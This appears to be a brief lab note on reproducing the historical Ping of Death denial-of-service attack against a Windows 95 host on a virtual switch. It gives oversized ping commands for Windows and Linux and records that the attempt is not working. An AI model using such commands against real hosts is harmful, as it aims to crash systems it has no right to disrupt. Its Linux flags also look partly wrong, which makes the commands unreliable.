Status: Not Working (Reason unknown)

History: https://en.wikipedia.org/wiki/Ping_of_death

Hosts Needed: VDE Switch, One of (Win 95), any OS capable of sending ICMP pings whose size if larger than 65,548 bytes (most).

Technique:

From a Windows Client:  
 ```ping  -l 65500 -w 1 -n 1 <ip address>```

From a Linux/Unix Client:  
 ```ping  -s 65500 -t 1 -n 1 <ip address>```


Notes: This is currently not working. No idea why. Possibly VDE is doing something that prevents packets larger than the spec, or messes with fragmentation or something
